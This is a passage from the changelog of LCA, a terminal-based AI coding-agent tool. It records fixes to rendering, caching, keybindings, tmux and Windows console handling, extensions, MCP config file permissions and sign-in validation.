  ~/.lca/themes/)` — naming what to do, and where themes live. A flag validated without
  a record gets an extension-only sentence rather than inheriting another flag's noun,
  so this cannot come back with the next resource flag.
- **`mcp.json` is written atomically and owner-only, and its Windows restriction is
  real** (gh #267). The file holds server configs, `env` and `headers` — credentials by
  design — and was persisted with an in-place `std::fs::write`, so an interrupted write
  truncated it and the process umask decided who could read it. The write now goes to a
  temp file beside the target, is restricted **before** it is published (`0600` on Unix;
  on Windows the same owner-only ACL call the credential store uses), then renamed over
  the target — so a failed write leaves the previous file byte-identical instead of
  destroying your servers. **The Windows half was a doc comment and no code**: the fix
  that introduced the atomic write claimed "an owner-only DACL on Windows" while having
  only a `#[cfg(unix)]` branch; `lca_tools::set_owner_only` is now a shared public helper
  and both callers use it. Also: `/mcp exposure <server> <level>` used to reply with the
  whole argument (`` `filesystem direct` exposure: direct ``) instead of the server name.
- **A narrow tab rail keeps its close button, and `0` no longer jumps to tab 1** (gh #326).
  The vertical `TabsWidget` formatted the whole row — marker, index, title, flags and the
  `×` — and truncated *that*, so past a certain width the glyph was cut away while the
  click region still sat on the last surviving column: the user saw no close button, and
  clicking a letter of the title closed the tab. Truncation now applies to the title only,
  with the `×` reserved first, and the region is found by locating the painted glyph rather
  than by taking the row's last column. The priority order when a rail narrows is `×`, then
  the marker/index, then whole flags, then the title — a rail one cell too narrow loses a
  title character, and a very narrow one shows the `×` alone. `0` is now a no-op instead of
  selecting the first tab (`0.saturating_sub(1)` made it one).
- **The mermaid parse cache no longer evicts in arbitrary hash order** (gh #579). #325 gave
  it `cache.keys().next()`, and `HashMap` iteration order is hash order, so the victim had
  no relation to recency: a diagram **actively on screen** could be evicted by an unrelated
  insert and re-parsed on the next frame. Measured on the pre-fix build — **37 wasted
  re-parses across 60 repaints** of one visible diagram while 60 others scrolled past it.
  The cache now uses the engine's shared `LruCache` (gh #323), so `lca-tui` has one eviction
  policy again rather than two. The NFR-24 guard is widened from `engine/` to the whole
  crate, which is the gap that let this survive a cycle: a new cache in `widgets/` using the
  old idiom now fails, and the sweep `rg 'keys\(\)\.next\(\)' crates/lca-tui/src` returns
  nothing but comments.
- **One cache eviction policy, per-terminal Kitty state, and two Windows console checks**
  (gh #323). Four engine-robustness defects. The width cache evicted
  `HashMap::keys().next()`, whose position is hash order, so the victim was arbitrary and
  a hot width could be dropped by the next cold insert exactly when the cache was working
  hardest; it now uses the engine's one `LruCache` (least-recently-used, deterministic
  tie-breaking), so the policy is stated once instead of re-decided per cache. The Kitty
  keyboard protocol flag was a process-global `AtomicBool`, so two terminals could not
  disagree — whichever negotiated last decided how `\x1b\r` read everywhere — and every
  test that set it raced every other; it now belongs to each terminal's
  `KeybindingsManager`, and `matches()`'s signature is unchanged so no caller changed. On
  Windows, `SetConsoleMode`'s return values were ignored, so a refused raw mode left the
  app believing it was in raw mode; refusals now surface through
  `Terminal::raw_mode_error` with the OS code, as an error rather than a panic. And
  `wait_stdin` consumed and discarded non-key console records, so a
  `WINDOW_BUFFER_SIZE_EVENT` never reached the loop and a resize was painted a tick late;
  the wait now reports what it found.
- **Mermaid diagrams no longer leak memory on every repaint, and asymmetric nodes show
  their label** (gh #325). `split_edge` used `String::leak` for node identifiers, so every
  paint of a diagram — including every resize and every tick repaint — retained two
  allocations per edge forever; a long session with one diagram grew without bound.
  Measured before the fix at ~96 bytes per render of a three-edge flowchart. The leak bought
  nothing: its only caller copies the identifier into its own `String` immediately. The
  parsed diagram is now cached (bounded at 20 entries, evicted oldest-first, keyed by the
  exact source), so a repaint across a resize reuses the parse instead of repeating it.
  Separately, `Shape::Asymmetric` (`id>label]`) hand-built its middle row as spaces and
  dropped the label entirely; every shape now places its label through one helper, and the
  edge scanner tells an asymmetric opener from an arrow head so such a node works on
  either side of an edge.
- **A `hooks`-only lifecycle hook can no longer be implemented by an extension that will
  never receive it** (gh #578). `on-session-close` is exported by exactly one world,
  `hooks`, and the host dispatches it only to a handle that declares `hooks` — so a body
  written on a `ui`-, `tool`-, `provider`- or `command`-only extension was dead code. The
  trait's six hook methods were **required**, which meant the compiler forced every
  implementor to write them: the reference `ui` extension complied and shipped a dead
  `on_session_close` under a comment explaining it was dead, and 19 other extensions
  carried the same 114 no-op bodies. The methods now have default bodies, so an
  undeclared world inherits the observation no-op the dispatch filter already meant, and
  a NFR-24 guard fails if a native implementor defines a hook without declaring `hooks`.
  The docs now say plainly that `on_session_close` is not guaranteed to run — a crash
  skips it too — so the teardown that always runs belongs in the guest's `Drop`.
- **The reference `ui` extension's panel no longer leaks a shell or erases its own
  output** (gh #301). Two defects in the example every extension author copies. First,
  `on_session_close` was a no-op and `PanelSession` had no `Drop`, so each panel session
  left an interactive `sh`/`cmd.exe` behind; the host does eventually reap it
  (`PtyChild::drop` kills the tree), but only when the whole session's capability engine
  drops — measured: a dropped extension whose engine was still alive left a live `sh`.
  Both nets now exist and share one idempotent teardown. Second, the panel drained up to
  4 KiB per frame and kept nothing, so any frame drawn when the program had produced no
  new bytes showed a bare header — the panel flickered between content and blank. It now
  keeps a bounded rolling screen (16 KiB / 200 rows, trimmed on a line boundary, escape
  sequences stripped) and draws that, so a quiet frame redraws what is already there.
  A session that exits says `session ended (exit N)` instead of freezing on its last
  output.
- **An expanded diff card no longer prints the result twice** (gh #328). The diff block
  was followed by the general command-output block with no `else` between them, so a
  result carrying a diff was rendered by both — an `edit` printed its summary twice, and
  a tool whose result *is* the diff printed every line twice (three copies in the worst
  case, headers included). A card's body is now one choice: a diff, or general output.
  A trailing note the diff does not contain still appears, once, after the diff.
- **Switching tabs no longer leaves a dialog pinned over the new tab** (gh #333).
  `/extensions`, the extension manager, `/mcp`, an install confirmation and the
  login/permission prompts belong to the tab that opened them, so a switch closes
  them; the draft and scroll position still come back when you return. The list of
  surfaces is no longer maintained by hand — a new overlay fails a named test rather
  than leaking onto the next tab.
- **A skill file with no header no longer loses its first lines** (gh #304). If a
  `SKILL.md` opened with a sentence containing a colon — `Note: this repo needs Rust
  1.85.` — that sentence was read as an unknown header field and dropped, so the part
  of the instructions that sets the scene never reached the model and nothing said so.
  A line is header only when it is one of the four known fields; anything else starts
  the instructions. Fenced headers (`---`) behave exactly as before.
- **MCP sign-in no longer trusts a metadata document blindly** (gh #290). The
  `WWW-Authenticate` challenge a `401` carries now survives into sign-in on every
  path — including a failed one, so a stale pointer can never steer the next
  attempt — and the document's own claims are checked: a wildcard or loopback
  authorization server named by a **remote** server is refused, and one sign-in
  reaches at most 8 hosts.
- **`Space` in `/settings` both toggles and types** (gh #386 gap 3). With no search
  typed it changes the highlighted setting, as `Enter` does; once the filter has
  text, a space lands in the filter instead. Neither job had to be given up.
- **The highlighted setting's description is shown whole** (gh #386 gap 3). The row
  carries a description column, so the sentence on it was always cut short; it now
  wraps below the list, and follows the cursor as you move. On a terminal too short
  for the extra rows it falls back to the old one-line hint rather than squeezing the
  list.
- **A list no longer scrolls itself under a still mouse** (gh #386 gap 2).
  Moving the pointer over a picker moved the highlight, and every picker's window is
  centered on its highlight — so a *stationary* cursor sitting over `/model`
  re-centered the list, which changed the row under the pointer, which moved the
  highlight again. The list walked itself to the end without the mouse moving.
  Hovering now selects nothing (pi's rule); a **press** previews a row, a release on
  that same row confirms it, and a release anywhere else puts the selection back
  where you left it. The wheel moves one row per notch with no acceleration, and the
  same fix covers the autocomplete popup, whose window is centered the same way.
- **A copy now says what actually happened** (gh #374 gap 4). Three distinguishable
  confirmations instead of one ambiguous one: `✓ copied to clipboard` only when a
  clipboard tool verified the write; `? copy sent as OSC 52 - the terminal may have
  ignored it` when only the escape could run; `✗ could not copy: no clipboard here
  (try /fullscreen)` when nothing could. The old text for the middle case opened
  with "copied", so a terminal that accepted `OSC 52` and did nothing (macOS
  `Terminal.app`, tmux with `set-clipboard off`) looked exactly like a success. The
  caveat and the failure also stay on screen longer than the success, because they
  are what you have to read.
- **Right-click pastes in fullscreen on Windows** (gh #374 gap 4). A right-button
  press used to start a text selection; on Windows Terminal and `conhost` it now
  pastes the clipboard into the composer, and says so - or says there was nothing to
  paste. Windows only, and never inside VS Code's integrated terminal, which owns
  that gesture itself.
- **Dragging backwards keeps the word you double-clicked** (gh #374 gap 3).
  Double-click a word and drag left, or up to a previous line, and the word
  vanished: `Selection::update` adjusted only the focus column against the
  current line's copy of the anchor range, never flipping `anchor`, so the
  grabbed word fell out of the normalized range and the copy was empty. The
  initial word/line range is now remembered with its row (pi's
  `selectionInitialRange`) and the endpoints are derived from it, comparing
  `(row, column)` so a drag up counts as backwards whatever its column. Dragging
  back past the anchor restores exactly what a straight drag would give. Line
  granularity takes the same path; character granularity is unchanged.
- **`Alt+Tab` keeps the selection you were about to paste** (gh #374 gap 2).
  Drag-select a command in fullscreen, release, then switch to a browser to paste,
  and the terminal reports the focus change *after* your release — which LCA read as
  "throw the selection away". A finished selection now survives leaving the window;
  an interrupted drag (a press you never released) keeps nothing, because a
  half-dragged highlight has no coherent range. Every other gesture state still
  aborts, so nothing is left armed to fire on return. This also fixed the reason the
  bug could not reproduce before: fullscreen never asked the terminal for focus
  reports at all, and the report would have been dropped as an unknown key even if
  it had arrived.
- **The IME candidate window follows the field you are typing into** (gh #371 bug 3).
  Exactly one caret marker may be live in a frame, and it belongs to whoever owns
  the keyboard. With a picker, search or modal open the composer kept emitting its
  own, so a CJK or emoji input method opened its candidate list at the inactive
  bottom editor — or nowhere, when the overlay covered that column. Every
  keyboard-owning surface now takes the caret: `/model`, `/resume`, the
  `/extensions` filter, `/settings` search and inline edit, `/tree` bookmark
  editing, the masked `/login` field, the `/mcp` sign-in field, host dialogs'
  input and select, and the `Ctrl+R` transcript search. The caret is painted in the
  composer's own form, and a surface with no text field (a `[y/n]` confirm, a
  permission prompt) now carries none rather than the composer's.
- **A multi-step login keeps its trail instead of clobbering it** (gh #398 gap 2).
  Every step used to clear the one before it, so by the time a login failed the URL
  you had been told to visit and the code you had been told to paste were gone —
  exactly what you need to work out which step went wrong. Each finished step now
  stays on the modal above the next one, a value you typed renders as input
  (`> value`) rather than as prose, and the whole trail moves into the transcript
  when the flow ends, so scrolling cannot lose it. A step collected as a secret is
  shown as asterisks and is never stored in the clear; the flow also windows its
  trail from the newest end, so a long history can never push the live prompt out
  of view.

### Changed
- **The built-in `dark` and `light` palettes are calibrated, not hand-picked** (gh #387
  gap 3). Every accent — success, error, warning, accent and the accent border — now sits
  at one perceptual lightness (OKHSL `67%` dark, `41%` light), so a warning and a success
  read at the same weight and differ only in hue and saturation. `muted` and `dim` keep
  that weight at near-zero saturation. The pure-`#ffff00` warning and the `#8abeb7` teal
  are gone, and every accent clears the 4.5:1 contrast floor on the surfaces it is
  painted on. Custom theme files are unaffected.

### Fixed
- **Leaving fullscreen keeps the whole session, with its colours** (gh #374 gap 1).
  Quitting while in fullscreen wrote only the frame it was showing — a 200-line
  session left 24 rows in the scrollback, everything above was gone — and ran
  `strip_terminal_sequences` over each row first, so even those 24 came back as
  uncoloured plain text. The exit now hands back the **document** (the transcript's
  every row, then the dock) with syntax, diff, markdown and theme colours intact,
  stripping only LCA's own in-band markers (the caret marker and any `OSC 133`
  zone prefix) — pi's `afterTerminalStop` shape. It goes out as one synchronized
  block with autowrap off, so a 200-row write lands atomically instead of
  reflowing per line. The fullscreen chrome — tab bar, app-drawn scrollbar,
  overlays, toasts — is deliberately not in the dump: it is screen state, not
  history. Measured in a real 100×24 pane: before, 2,426 bytes after `?1049l`,
  the oldest card missing, **0** SGR sequences; after, all eight cards, **323**
  SGR sequences, the dump 13,480 bytes.
- **`terminal.clear_on_shrink` works** (gh #538). The scrollback renderer gained pi's
  behaviour a cycle ago (gh #372 bug 4), but nothing in production ever called the
  setter: the config key parsed, merged, defaulted and did nothing, and the doc row had
  to say so. The tunable now travels from the merged config through the interface's
  `DisplayTuning` to the renderer, on the initial screen and on every `/fullscreen`
  switch back — one seam, so the two construction paths cannot drift. Off by default, as
  pi ships it; it also appears in `/settings` for the first time.
- **The completion popup's descriptions zigzagged, and rows had no provenance** (gh #386
  gap 1). Each row placed its description right after its own label, so the column moved
  with every label length; descriptions now share one column measured from the widest
  visible label and clamped to 12–32 cells, and the column disappears entirely on a pane
  40 cells wide or narrower (or when too little room would be left for it). Rows also say
  where they came from — `[skill]`, `[extension: name]`, `[prompt: project]` — so
  `/deslop`, `/debug-models` and `/skill:deploy-cloudflare` are no longer interchangeable,
  and two same-named commands from different scopes can be told apart.

- **On Termux, the soft keyboard no longer wipes the transcript** (gh #372 bug 3).
  Showing or hiding the on-screen keyboard changes the terminal height by 10-15 rows
  every few seconds, and each change ran a full re-render that cleared the screen *and
  the scrollback* - so the history a reader was looking at vanished every time they
  touched the prompt. A **height-only** change is now exempt on Termux, detected by its
  own `TERMUX_VERSION` rather than a `TERM=screen` guess. The exemption is narrow: a
  width change still rebuilds, because wrapping genuinely changes.
- **The viewport is no longer padded to terminal height when nothing needs it** (gh #372
  bug 2). The padding exists so an overlay lands at the visible bottom, but it ran on
  every frame, so a frame shorter than the terminal was resized up to `height` and the
  blank rows went into the scrollback. It is now conditioned on an overlay actually
  being open, checked through one predicate that covers every overlay the composer can
  draw.
- **A terminal's own reply could be typed into your prompt** (gh #366 gap 3). Startup
  queries split across two packets by a slow SSH link or a multiplexer left a half-arrived
  answer in the input buffer, which timed out and was delivered as text — so literal
  `[?62;1;2c` appeared in the composer before you typed anything. A fragment that could be
  the start of a reply LCA asked for is now dropped instead, along with that reply's tail;
  anything not shaped like one of those replies is still delivered as your input, and a
  bare `Escape` still arrives within its usual 10 ms.

- **`Shift+Enter` no longer submits a half-written prompt on Apple's Terminal.app or
  a Windows console** (gh #367). Those terminals drop the Shift modifier, so
  `Shift+Enter` arrives as a bare `\r` — byte-identical to `Enter` — and the
  information is gone before LCA sees it. A user reaching for a newline therefore
  sent a partial prompt to a paid model and lost their place. Since the bytes cannot
  distinguish the two, `\r` now has a **policy** on those terminals rather than a
  parse: it inserts a newline, because an accidental newline costs one keystroke
  while an accidental submit costs a prompt, a charge, and the draft. The policy is
  scoped to the detection — everywhere else `Enter` submits exactly as before — and
  `LCA_SHIFT_ENTER=0` turns it off (or `=1` on for any terminal). Terminals that do
  report Shift (Kitty CSI-u, xterm `modifyOtherKeys`) are untouched, and
  `\`+`Enter` keeps working everywhere.

- **`@file` completed only at the very start of a line** (gh #380 gap 1). The prompt
  extraction was `strip_prefix('@')`, so `Check @src/main.rs`, `(@src/m` and CJK
  `请查看，@src/main.ts` never proposed a file — the feature worked in the one position
  nobody types it in. `@` now completes wherever a *word* starts: line start, ASCII
  whitespace, and CJK punctuation. `a@b.com` still opens nothing (the `@` is inside a
  word), a closed wrapper stays part of a route (`app/[slug]/pa`), and `/` is
  unchanged — it still opens the command menu only at line start, so a mid-sentence
  url or path never raises one.
- **Streamed output no longer waits for the next keystroke to be noticed** (gh #370
  flaw 1). The interface's only blocking point was a 50 ms poll of the *stdin*
  channel, and nothing else could wake it: a streamed token, a shell chunk, or a
  permission request sat in its own channel until the timer elapsed. That capped
  streaming at 20 frames a second and added up to 50 ms of latency to the first
  streamed token. Every producer now signals a wake channel and the loop blocks on
  that instead, so a delta paints on the next tick of the loop rather than the next
  tick of the clock. Input is still taken first on every iteration - a keystroke is
  never queued behind a producer - and 200 ms of idle still paints nothing.
- **A program that prints `OSC 11` could repaint LCA's theme mid-session** (gh #379
  gap 1). The terminal-colour reply handler had no lifecycle: it applied every
  background answer it ever saw, so `ls` with colour, `git`, or any program echoing
  its own background could switch the palette under the user. The startup query now
  closes with a `DA1` sentinel (`ESC [ c`) — which every terminal answers whether or
  not it understands `OSC 11`, and answers **in order**, so its arrival proves the
  colour replies are done or absent — and a reply is applied only while the query is
  open or within 250 ms of it closing. That window is what keeps a late answer over a
  slow SSH link landing while a stray one printed seconds later does not. The theme
  itself is chosen from `COLORFGBG`/defaults at startup, so a terminal that answers
  nothing still gets one immediately.


- **One long link no longer starves every other column in a table** (gh #384). The
  table layout measured its columns on the raw Markdown, so `[link](https://…/a/very/long/path)`
  counted 42 columns while painting 4, and `count`/`status` beside it were squeezed to a
  single character each and wrapped down the pane one letter per row. Cells are now
  rendered once and that rendered form is measured *and* painted, so the layout and the
  painter cannot disagree. Fixed with it: a wrapped link inside a table lost the
  terminator of its hyperlink, which made the rest of the row disappear as link payload.
- **`Ctrl+W` deleted a whole path instead of a word** (gh #383 gap 1). Word motion only
  knew about spaces, so on `crates/lca-tui/src/widgets/editor.rs:42` a single `Ctrl+W`
  erased all 43 characters, and on `foo.bar(baz_qux)` it erased the entire call. A word
  is now a run of letters, digits and `_`, a run of punctuation (`...`, `()->`), or
  whitespace - so `Alt+Left` stops at each path segment and `Ctrl+W` removes exactly what
  `Alt+Left` crosses. A pasted block's marker moves as one token.
- **A keybinding on a shifted symbol could never fire** (gh #377). In a terminal that
  reports the physical key (`Ctrl+Shift+/` arriving as `/` plus a separate `?`), a binding
  written the natural way - `ctrl+?`, `alt+~` - compared the produced symbol against the
  physical one and missed, so the only spelling that worked was `ctrl+shift+/`, which a
  user had to discover by accident. Both spellings now work: a shifted symbol is matched
  by the symbol it produces, with any other modifier preserved, and the physical spelling
  keeps working unchanged.
- **Text after a selected or overlaid run could inherit the wrong colour** (gh #378
  gaps 1-2). Two defects in the width/slice path: a style arriving exactly at the seam
  of a slice was emitted before the style it replaced, so a reset and a colour came out
  reversed and unstyled text turned red; and the width fast path rejected every line
  carrying styling, so re-rendering after a theme change or a resize ran full grapheme
  segmentation and a cache lookup for every row on screen. Slices now keep their style
  order, and a styled line is measured by a single pass over its bytes.

- **The scrollbar no longer punches a hole in shaded blocks** (gh #375 gap 2).
  The scrollbar cell was built by truncating the line, padding with spaces and
  appending the thumb glyph, which discarded the line's background: on a shaded
  user message or a banded code block the rightmost column rendered on the
  terminal's default background, a one-cell hole down the right edge. The cell
  now re-applies the block's own background behind the glyph - the scrollbar owns
  the foreground, the block keeps its background - and the `get_active_background_ansi`
  extractor that already existed for this is finally called on that path. The
  `▲`/`▼` stepper cells had the same hole and are fixed with it.

- **`Home` and `End` no longer fight the editor for the transcript** (gh #375
  gap 4). `home` was bound both to `tui.editor.cursorLineStart` and to
  `tui.altScreen.top`, and `run` returned early on the viewport's matcher before
  the editor saw the key, so `End` always jumped to the live bottom and `Home`
  could teleport the view instead of moving the caret. Plain `Home`/`End` now
  belong to the editor unconditionally; the viewport's top and bottom are
  `Ctrl+Home`/`Ctrl+End`, which is pi's split. Only the defaults changed, so a
  user remap still wins. `tui.altScreen.top` had never been acted on at all and
  now works; `tui.altScreen.pageUp`/`pageDown` were dead bindings and now scroll
  by a page less a four-row overlap (gh #375 gap 5).

- **Overlays drawn over short lines landed in the wrong place** (gh #373 bug 1). The
  splice that places the panel's drawer tab `◀` and the `↓ Jump to latest message`
  indicator never padded the row up to the column it was asked for, so on any line shorter
  than that column - which is most lines - the overlay was drawn immediately after the
  text instead of where it belonged. Splicing now measures and pads in cells, so a
  two-column character sitting on a seam no longer shifts the overlay or makes the row
  wider than the terminal.
- **A toast wiped the terminal's scrollback** (gh #372 bug 1). In the default scrollback
  renderer the toast painter was handed the whole session document instead of the visible
  frame, so it wrote the message into the document's second line - hundreds of rows above
  what the user could see. The renderer saw a change it could not reach incrementally and
  did a full redraw, which clears the screen *and* the scrollback: every notification
  destroyed the history behind it, and the message itself was never visible. The painter
  now takes a screen slice by contract, and the scrollback path slices the frame out first,
  the same way the modal overlays already did.
- **A long prompt hid part of itself with no sign, and the status row collided with
  the overflow count** (gh #388 gap 1). The composer drew every line of the prompt, so a
  long one pushed the input frame off the top of the screen; and had anything reported the
  hidden rows on the border row, it would have written over `Working`. The composer now
  shows a bounded window that follows the caret (30% of the terminal's height, never fewer
  than five rows), and the border names what is out of view (`↑ N more` above, `↓ N more`
  below) alongside the status, giving up the words before the count when the row is too
  narrow to hold both - a bare spinner is the floor. Nothing hidden leaves the border
  exactly as it was.
- **A caret scrolled out of view could desynchronise the main screen, and the painted
  caret reset the colour of the text after it** (gh #371). Two rendering-contract bugs:
  the scrollback renderer recorded the cursor row it *asked* for while the terminal
  clamped the result to the visible viewport, so a later frame's diff started from a
  screen row that never existed and the differential rendering corrupts; and the painted
  caret closed reverse video with a full `\x1b[0m`, stripping the foreground, background
  and decorations of everything after it. A caret outside the viewport is now treated as
  unaddressable (the hardware cursor hides rather than parking on an unrelated line), and
  the caret closes with `\x1b[27m` so the text around it keeps its own style.

### Added
- **`/reload` now covers editor key bindings, so a new cursor or newline binding works
  without a restart** (gh #332). The prompt editor kept the key map it was built with,
  so a reloaded `tui.editor.*` or `tui.input.*` binding was accepted by app-level
  hotkeys while the editor ignored it — and `/hotkeys` printed a map the editor was not
  using. The key map now has one owner: replacing it updates the editor, the rendered
  hints and the map `/hotkeys` prints together, and it cannot be replaced from outside.
- **In fullscreen, everything below the session tab bar was one row out** (gh
  #331). The tab bar owns the top row, and four separate places computed the
  transcript window without taking it off — so a click on a tool card or reasoning
  run landed on the row above it, the scrollbar's `▲` never fired, the maximum
  scroll was one row short of the content, and a hover over a tool header described
  the card below it. They are now one calculation: the window is the terminal height
  minus the dock minus the tab rows, and a click or hover row is offset once, in one
  place. Scrollback mode has no bar above the transcript, so nothing there moved.

### Added
- **The startup header shows the LCA logo** (gh #399). Three lines: the mark
  beside `v<version> (abi <abi>)`, a line of key hints, and a line telling you how
  to see more. The mark is drawn from the owner's grid as half blocks, so it holds
  two pixel rows per terminal row, and its three colours are the logo's own — they
  are **not** theme roles and do not move on a `/theme` switch. Every key on the
  hint line resolves from the live keybindings (a rebind changes the header; an
  unbound action is omitted rather than shown blank). A narrow terminal degrades to
  the wordmark and then to the version line alone instead of wrapping the art, and
  Apple's Terminal always gets the wordmark because it mishandles half blocks.
  `ui.quiet_startup` still wins: `"header"` keeps the version line, `true` shows no
  header.

### Fixed
- **`/model` search ranks the real model above the proxies that resell it**
  (gh #396). Searching the display label meant `openrouter/openai/gpt-5` outranked
  the direct `openai/gpt-5`, because the proxy's label contains the model's whole
  name; it also missed transpositions like `4ogpt`. The search now scores the model's
  **identity** (provider, `provider/id`, bare id) provider-first — pi's
  `getModelSelectorSearchText` shape — so an exact id beats a prefix beats a fuzzy
  hit, and `4ogpt` finds `gpt-4o`. Multi-token queries (`4o gpt`) match across the
  fields, and the unfiltered list has a defined order: the current model, then the
  saved default, then alphabetical.

- **`/thinking` gains save-as-default, and both pickers say so** (gh #396). A
  thinking choice was session-only with no route to a default while `/model` had
  `Ctrl+S`; the thinking picker now saves through the same key, the same
  `persist_setting` call, and the same hint row. The hint is built from the live
  keybindings on both pickers, so a rebind reaches the row a reader sees.

### Added
- **lca checks your tmux keyboard setup and says what to run when it is wrong**
  (gh #400 gap 4). tmux reports `Ctrl+Shift+<key>` and `Shift+Enter` only with
  `extended-keys` on, and it is off by default — so the chord never arrives and the
  editor looks broken rather than the terminal. The check runs inside tmux only
  (outside it costs no subprocess), never delays the first frame, and reports into
  the header's `ctrl+o` detail section rather than the conversation. It is silent
  when tmux is healthy and when the check cannot run, and `quietStartup` suppresses
  it. `extended-keys-format` is mentioned as stability advice only: lca parses both
  of tmux's encodings, unlike pi, which needs `csi-u`.

### Fixed
- **The harness no longer mistakes a padded row for a stale layout** (gh #522).
  `wait_for_layout_width` measured the pane with `capture-pane -J`, which joins
  tmux's soft wraps. A row the app pads to *exactly* the pane width fills it, so
  tmux treats the next row as a continuation and the join concatenates them: a
  healthy 60-column pane reported 140. The width is now measured on the plain
  capture with a wrapping run detector, so a stale layout is still caught and a
  correct one is no longer reported as broken.

- **The real-terminal harness waits for a resize to take effect, not 500 ms**
  (#489). `Tmux::resize` slept a fixed half-second and hoped; under a parallel
  suite the app can still be laying out at the old width when a row starts, and
  `e2e_tree_layout`'s navigator then drew a 140-wide box into a 60-column pane —
  invisible in `capture-pane` (tmux wraps it, so every physical line still fits)
  and visible only with the wraps joined. Rows now wait on
  `wait_for_layout_width`, which polls the joined capture. No assertion changed;
  what changed is *when* the row reads.

- **The `/extensions` filter no longer types `[` on arrow keys, Home/End, PageUp/Down
  or a paste** (gh #329). The fallthrough arm scanned the raw input payload for its
  first printable character; an escape sequence starts with `ESC` (a control
  character, skipped) and continues with `[` (printable), so `Left` pushed `[` and a
  few presses left `[[[`, matching nothing. The field now takes parsed text through
  the same `printable`/`paste_text` helpers every other text field already used —
  which is why they were immune — so an unhandled key is simply not text. A typed
  `[` still works, and a bracketed paste fills the filter with its payload.

- **A disabled extension now runs nothing, and stays disabled after `/reload`**
  (gh #266). Disabling `mcp` had no effect *and* `McpManager::load` spawned every
  configured stdio child and opened every remote connection anyway — a user said no
  and the program did it regardless. The decision is now read before anything
  connects, so a disabled server cannot reach the spawner. The same shape existed in
  a second place: `register_compaction` registers into a live registry on `/reload`,
  after `assemble`'s sweep, so a disabled `compaction-default` silently came back.
  Late registrations now go through `registry::register_gated`, which applies the
  decision at the registration rather than depending on a later sweep.

### Changed
- **A compaction summary is now one collapsed card, not a wall of text** (gh #393).
  Each compaction renders as a single line naming its strategy, the record range it
  replaced and, when known, how many entries — `ctrl+o` (the existing expand action)
  reveals the full summary and collapses it again. Expansion is per card: it
  survives a streaming delta, and a new compaction always arrives collapsed. A
  branch summary gets the same card; it previously rendered nowhere at all on
  resume. The stored session log is unchanged — this is presentation only.

### Added
- **A one-line startup header that expands, and collision notices that speak**
  (gh #400 gaps 2 and 3). The header printed a version line, a `context:` line
  listing every AGENTS.md path, and a counts line on every launch — a wall at the
  top of a session nobody asked to read. It is now one line naming the counts and
  the key that reveals the rest (`ctrl+o`, the interface's existing expand key, not
  a new chord); pressing it opens the full table — every context path, one row per
  non-empty resource section — with empty sections printing nothing and long paths
  shortened by an ellipsis rather than staggering the frame. The expanded state
  survives `/new`.
  Separately: when two extensions claim one name, `ExtensionRegistry` already
  recorded a `CollisionReport` and **nothing read it**, so a user who installed an
  extension and found the bundled one answering had no way to learn why. A launch
  now prints `extension "formatter" collision: ✓ … / ✗ … (skipped)` — the name,
  both sides and which won — and it shows **even with `ui.quiet_startup = true`**,
  because a shadowed extension is a diagnosis, not decoration. What loads is
  unchanged: the winner runs, the loser is skipped for the session (FR-EXT-11).
  Gap 4 of #400 (the tmux extended-keys doctor) remains open.
- **`#` completes issue numbers from `gh` inline in the prompt** (gh #408). This is
  the first consumer of a new trigger seam: an autocomplete provider declares the
  characters it owns and handles those tokens itself, delegating every other token
  down the chain — so a trigger cannot shadow `/`, `@`, or file paths by
  construction. A query has a hard deadline (a slow or failing answer is one dim
  `(unavailable)` row, never a frozen editor or a modal), a newer keystroke
  supersedes an older query so a stale row never overwrites newer text, typed rows
  carry their `[origin]` tag, and an unchanged token reuses its previous answer.
  Registering `/`, whitespace, or a multi-character prefix is refused. The WIT
  import and the `autocomplete.trigger` capability are the follow-up cycle.

### Fixed
- **`/resume` shows forks as a tree** (gh #395, gap 1). It was a flat
  chronological list, so a fork family — the ordinary case after a few `/fork`s —
  read as unrelated rows and the only ordering was last-write time. A forked
  session now heads its own block with its descendants under it, connected by
  `│`/`├─`/`└─` and correct at every depth, and a block sorts by its **subtree's**
  latest activity: a busy fork lifts its parent, because that is usually where the
  work you are looking for went. Typing a query flattens to the scored list and
  clearing it restores the tree. A session whose parent was deleted shows as a root
  rather than disappearing; a malformed self/cycle linkage is broken into roots
  instead of followed, so the picker cannot hang. The linkage is ADR-0046's
  `fork-point` record's `parent_session` — which the store already read into
  `SessionSummary` — not pi's `parentSessionPath`, so **no storage change** was
  involved. Gaps 2–5 (streaming progress with touch preservation, hierarchy
  colours, safe delete, scope toggle / rename / full-text) remain open.
- **A `/settings` cycle no longer destroys a custom value** (gh #397). The stops on
  a row's cycle are now `default` plus the presets **union the value the file
  holds**, union-sorted, so a hand-set `ui.fullscreen_wheel_lines = 4` — not one of
  `1, 2, 3, 5, 10` — is a stop like any other and cycling returns to it. The old code
  looked the current value up in the preset list and fell back to index 0 on a miss,
  so the *first* keypress wrote the second preset and the user's value was gone with
  no way back: a one-way door on a config file, the same defect the tri-state fix
  closed for booleans, in the enum case. `default` leads the cycle and is written as
  a key removal (the existing unset contract), which is what makes
  `custom → default → a → b → custom` close. Masked secrets are never added as a
  stop.
- **Stepped settings wizards, with cancel meaning nothing happened** (gh #397). A
  related group (a model and its thinking level) can be walked as ordered steps
  instead of toggled one key at a time, with each pending choice visible and the
  current step marked. Every step before the last is a proposal held in a pending
  map, so `Esc` at the last step applies **nothing** — not the steps already
  confirmed — and a later step that depends on an earlier answer reads the *pending*
  choice, never the applied one. Committing writes through the same
  `persist_setting` seam `/settings` uses, in walk order, and returns the cursor to
  the row that opened the wizard.
- **Sign-in URLs are copyable in one key over SSH and tmux** (gh #398, gap 1). A
  sign-in URL is 180-300 characters, so it wraps across three to five rows;
  dragging the mouse across them copies the hard newlines at the wrap seams plus
  the modal's padding, and what reaches the browser is broken. `OSC 8`
  click-through - the local-desktop escape hatch - is unavailable exactly there,
  so the URL *is* the only way to finish the login. Both surfaces that show one
  (`/login`'s waiting screen and `/mcp`'s sign-in screen) now offer one key
  (`app.message.copy`, resolved from the live registry so a rebind changes the
  hint) that copies the URL byte for byte, with `Copied URL to clipboard`
  replacing the hint **in place** for a few seconds, and a short
  `Ctrl+click to open` label that is itself the link - drawn only where the
  terminal forwards `OSC 8`, because a hint you cannot follow is worse than none.
  Two defects fell out of doing it: the `/mcp` sign-in screen ignored the copy key
  entirely (the modal owned the keyboard and the key was refused with it), and the
  CLI's pre-wrapped `OSC 8` label was escaped by `sanitize_block` into the visible
  text `\x1b]8;;`, printing the URL twice behind garbage and stopping
  `linkify_urls` from linking it at all. Receipt: a real 264-character
  authorization URL in a real tmux pane, copied through `OSC 52`, decoded
  byte-identical with no newline and no escape; the same URL reconstructed from
